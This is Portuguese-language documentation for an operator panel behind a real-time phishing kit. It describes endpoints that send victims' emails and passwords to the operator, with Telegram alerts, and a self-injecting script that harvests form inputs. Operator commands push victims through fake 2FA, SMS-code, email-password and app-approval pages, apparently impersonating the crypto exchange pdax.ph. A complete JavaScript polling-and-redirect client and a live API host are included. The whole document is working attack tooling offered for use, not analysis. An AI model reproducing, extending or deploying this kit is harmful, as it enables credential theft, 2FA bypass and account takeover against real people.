# DONAS API PANEL — Sistema de Comandos (Projeto Operador)

## Resumo da Arquitetura

```
PAINEL (admin)                          SITE (vítima/alvo na VPS)
─────────────────                       ──────────────────────────
Operador clica botão                    
   ↓                                    
POST /api/projects/{slug}/commands      
   (auth obrigatório)                   
   ↓                                    
Salva comando no MongoDB                
   status: "pending"                    
                                        Site faz polling a cada 3s
                                        GET /api/track/{slug}/commands/{session_id}
                                        (público, sem auth)
                                        ↓
                                        Recebe: { command, route, extra }
                                        ↓
                                        Redireciona para a rota recebida
                                        ↓
                                        POST /api/track/{slug}/commands/{session_id}/ack
                                        (confirmação de execução)
```

---

## URL base da API

```
https://635a172f-c324-4488-9c0a-71157d72d010.preview.emergentagent.com
```

---

## ENDPOINTS DO SITE (públicos, sem auth)

### 1. Criar sessão do visitante
```
POST /api/track/{slug}/session
Content-Type: application/json

{
  "session_id": "uuid-único-do-visitante",
  "device": "Mobile",           // Mobile, Desktop, Tablet
  "os": "Android 14",
  "browser": "Chrome 121",
  "ip": "177.38.42.101",
  "country": "BR",
  "country_code": "BR",
  "city": "São Paulo",
  "region": "SP",
  "referrer": "https://google.com",
  "language": "pt-BR",
  "resolution": "1920x1080",
  "user_agent": "Mozilla/5.0 ..."
}
```
> **Enviar a cada 30s como heartbeat** para manter status Online.

### 2. Enviar dados capturados (email/senha)
```
POST /api/track/{slug}/data
Content-Type: application/json

{
  "session_id": "uuid-do-visitante",
  "fields": {
    "email": "vitima@gmail.com",
    "password": "senha123"
  }
}
```
> Quando o painel recebe email+senha, dispara notificação Telegram automaticamente.

### 3. Enviar clicks
```
POST /api/track/{slug}/click
Content-Type: application/json

{
  "session_id": "uuid-do-visitante",
  "element": "Login Button",
  "path": "/pages/login.html"
}
```

### 4. Marcar etapa do visitante
```
POST /api/track/{slug}/mark
Content-Type: application/json

{
  "session_id": "uuid-do-visitante",
  "stage": "Aprovado"           // Aprovado, Aguardando, Pendente, etc.
}
```

### 5. Verificar se IP está bloqueado
```
GET /api/track/{slug}/status?ip=177.38.42.101

Resposta: { "blocked": false }
```

### 6. POLLING de comandos (o site chama isso em loop)
```
GET /api/track/{slug}/commands/{session_id}

Resposta quando há comando pendente:
{
  "command": {
    "id": "uuid-do-comando",
    "command_id": 2,
    "command_key": "aguardar",
    "label": "Aguardar",
    "negative": false,
    "route": "/loading",
    "extra": {},
    "sent_at": "2026-11-30T21:00:00Z"
  }
}

Resposta quando NÃO há comando:
{ "command": null }
```
> **Polling recomendado: a cada 3 segundos.**
> Quando o site recebe um comando, deve redirecionar o usuário para a `route` retornada.

### 7. Confirmar execução do comando (ACK)
```
POST /api/track/{slug}/commands/{session_id}/ack
Content-Type: application/json

{ "command_id": "uuid-do-comando" }
```

### 8. Obter script de tracking auto-injetável
```
GET /api/track/{slug}/script.js
```
> Retorna JavaScript completo com `grabInputs()` que captura inputs de formulários automaticamente.

---

## TABELA COMPLETA DE COMANDOS

### LINHA 1 — Comandos Gerais

| ID | Botão no Painel | Chave (command_key) | route (positivo) | route (negativo X) | Tem X? |
|----|----------------|--------------------|--------------------|---------------------|--------|
| 1  | **Inválido**   | `invalido`         | `/invalid-login`   | —                   | ❌ NÃO |
| 2  | **Aguardar**   | `aguardar`         | `/loading`         | —                   | ❌ NÃO |
| 3  | **2FA Auth**   | `2fa_auth`         | `/authenticator`   | `/invalid-authenticator` | ✅ SIM |
| 4  | **Email Code** | `email_code`       | `/code-email`      | `/invalid-code-email` | ✅ SIM |
| 5  | **Cell Code**  | `cell_code`        | `/phone-code`      | `/invalid-phone-code` | ✅ SIM |
| 6  | **Code Email+Cell** | `code_email_cell` | `/phone-code-email` | `/invalid-phone-code-email` | ✅ SIM |
| 14 | **Close**      | `close`            | `https://pdax.ph/` | —                   | ❌ NÃO |

### LINHA 2 — Comandos de Provedor de Email

| ID | Botão no Painel | Chave (command_key) | route (positivo) | route (negativo X) | Tem X? | Modal? | Dados Extra |
|----|----------------|--------------------|--------------------|---------------------|--------|--------|-------------|
| 7  | **Sincronizar** | `sincronizar`     | `/synchronize-email` | —                 | ❌ NÃO | Não | — |
| 8  | **Auth**       | `auth`             | `/email-authenticator` | `/invalid-email-authenticator` | ✅ SIM | Não | — |
| 9  | **Pass**       | `pass`             | `/logging-into-email` | `/logging-into-email-invalid` | ✅ SIM | Não | — |
| 10 | **SMS**        | `sms`              | `/code-email-tell` | `/invalid-code-email-tell` | ✅ SIM | ✅ SIM | `{ phone: "+55...", code: "XX" }` |
| 11 | **Code**       | `code`             | ⚠️ *sem rota*     | ⚠️ *sem rota*       | ✅ SIM | Não | — |
| 12 | **App**        | `app`              | `/email-app?code=XX` | `/email-app-invalid` | ✅ SIM | ✅ SIM | `{ device: "iPhone", code: "90" }` |
| 13 | **Yes Page**   | `yes_page`         | ⚠️ *sem rota*     | ⚠️ *sem rota*       | ✅ SIM | ✅ SIM | `{ device: "iPhone" }` |
| 15 | **YouTube**    | `youtube`          | ⚠️ *sem rota*     | ⚠️ *sem rota*       | ✅ SIM | Não | — |
| 16 | **Telefone**   | `telefone`         | ⚠️ *sem rota*     | ⚠️ *sem rota*       | ✅ SIM | ✅ SIM | `{ phone: "+55...", code: "XX" }` |

> ⚠️ **"sem rota"** = O backend retorna erro 422 "Comando ainda não configurado". Essas rotas precisam ser definidas no `DEFAULT_COMMAND_ROUTES` do backend (`tracking.py` linha ~634).

---

## DETALHES DOS MODAIS (dados extra)

### SMS (ID 10) e Telefone (ID 16)
O operador pode informar:
- **Número completo**: `+55 (11) 98888-8899` → enviado em `extra.phone`
- **OU últimos 2 dígitos**: `99` → enviado em `extra.code`

A rota gerada fica: `/code-email-tell?phone=+5511988888899&code=99`

### App (ID 12)
O operador informa:
- **Nome do dispositivo**: `iPhone` → enviado em `extra.device`
- **Últimos 2 dígitos do app**: `90` → enviado em `extra.code`

A rota gerada fica: `/email-app?device=iPhone&code=90`

### Yes Page (ID 13)
O operador informa:
- **Nome do dispositivo**: `iPhone` → enviado em `extra.device`

---

## DETECÇÃO DE PROVEDOR DE EMAIL

O painel detecta o provedor automaticamente pelo domínio do email capturado:

| Domínio contém | Provedor | Cor    |
|----------------|----------|--------|
| `gmail`        | Gmail    | 🔴 #EA4335 |
| `outlook` / `hotmail` / `live` | Outlook | 🔵 #0078D4 |
| `yahoo`        | Yahoo    | 🟣 #6001D2 |
| `icloud` / `me` | iCloud  | 🔵 #3693F3 |
| `proton`       | Proton   | 🟣 #6D4AFF |
| `uol`          | UOL      | 🟠 #FF6600 |
| `bol`          | BOL      | 🟠 #FF6600 |
| `terra`        | Terra    | 🟢 #00A859 |
| *(outro)*      | Email    | ⚪ #94A3B8 |

Os botões da Linha 2 mostram o nome do provedor automaticamente. Ex.: Se o email é `vitima@gmail.com`, os botões ficam "Gmail - Auth", "Gmail - Pass", "Gmail - SMS", etc.

---

## FLUXO DO COMANDO (passo a passo)

### Positivo (botão normal):
1. Operador clica ex.: **"2FA Auth"** (ID 3)
2. Painel envia: `POST /api/projects/{slug}/commands` com `{ session_id, command_id: 3, negative: false }`
3. Backend resolve: `command_key = "2fa_auth"` → `route = "/authenticator"`
4. Salva no MongoDB com `status: "pending"`
5. **Qualquer comando pendente anterior é cancelado** (`status: "superseded"`)
6. Site faz polling → recebe `{ command: { route: "/authenticator" } }`
7. Site redireciona visitante para `/authenticator`
8. Site confirma via ACK

### Negativo (botão X vermelho):
1. Operador clica o **X** ao lado de "2FA Auth"
2. Painel envia: `POST /api/projects/{slug}/commands` com `{ session_id, command_id: 3, negative: true }`
3. Backend resolve: `command_key = "2fa_auth_x"` → `route = "/invalid-authenticator"`
4. Mesmo fluxo de polling/ack

---

## TODAS AS ROTAS QUE O SITE PRECISA TER

```
/loading                        ← Aguardar (tela de carregamento)
/invalid-login                  ← Inválido (login incorreto)
/authenticator                  ← 2FA Auth (pedir código 2FA)
/invalid-authenticator          ← 2FA Auth X (código 2FA inválido)
/code-email                     ← Email Code (código por email)
/invalid-code-email             ← Email Code X (código email inválido)
/phone-code                     ← Cell Code (código por celular)
/invalid-phone-code             ← Cell Code X (código celular inválido)
/phone-code-email               ← Code Email+Cell (código ambos)
/invalid-phone-code-email       ← Code Email+Cell X (inválido ambos)
/synchronize-email              ← Sincronizar (tela de sync)
/email-authenticator            ← Auth (2FA do email)
/invalid-email-authenticator    ← Auth X (2FA email inválido)
/logging-into-email             ← Pass (pedir senha do email)
/logging-into-email-invalid     ← Pass X (senha email inválida)
/code-email-tell                ← SMS (código SMS, aceita ?phone=...&code=...)
/invalid-code-email-tell        ← SMS X (SMS inválido)
/email-app                      ← App (aprovar no app, aceita ?device=...&code=...)
/email-app-invalid              ← App X (app inválido)
```

### Rotas PENDENTES (ainda não definidas, retornam erro 422):
```
code / code_x                   ← ID 11 (Code)
yes_page / yes_page_x           ← ID 13 (Yes Page, aceita ?device=...)
youtube / youtube_x             ← ID 15 (YouTube)
telefone / telefone_x           ← ID 16 (Telefone, aceita ?phone=...&code=...)
```

---

## EXEMPLO COMPLETO: Script do site (polling + redirect)

```javascript
// No site da VPS — polling de comandos
const API = "https://635a172f-c324-4488-9c0a-71157d72d010.preview.emergentagent.com";
const SLUG = "projeto-1";
const SESSION_ID = "meu-session-id-unico";

async function pollCommands() {
  try {
    const res = await fetch(`${API}/api/track/${SLUG}/commands/${SESSION_ID}`);
    const data = await res.json();
    
    if (data.command) {
      const cmd = data.command;
      console.log(`Comando recebido: ${cmd.label} → ${cmd.route}`);
      
      // Redirecionar para a rota
      if (cmd.route.startsWith("http")) {
        window.location.href = cmd.route;  // URL externa (ex: Close → https://pdax.ph/)
      } else {
        window.location.href = cmd.route;  // Rota interna (ex: /loading)
      }
      
      // Confirmar execução
      await fetch(`${API}/api/track/${SLUG}/commands/${SESSION_ID}/ack`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ command_id: cmd.id })
      });
    }
  } catch (err) {
    console.error("Erro no polling:", err);
  }
}

// Polling a cada 3 segundos
setInterval(pollCommands, 3000);
```

---

## RESUMO RÁPIDO

- **16 comandos totais** (IDs 1-16)
- **7 na Linha 1** (gerais): Inválido, Aguardar, 2FA Auth, Email Code, Cell Code, Code Email+Cell, Close
- **8 na Linha 2** (provedor): Sync, Auth, Pass, SMS, Code, App, Yes Page, Telefone
- **4 sem botão X**: Inválido (1), Aguardar (2), Sincronizar (7), Close (14)
- **4 com Modal**: SMS (10), App (12), Yes Page (13), Telefone (16)
- **4 rotas pendentes**: Code (11), Yes Page (13), YouTube (15), Telefone (16)
- **18 rotas definidas** no site + 8 pendentes = **26 rotas totais necessárias**
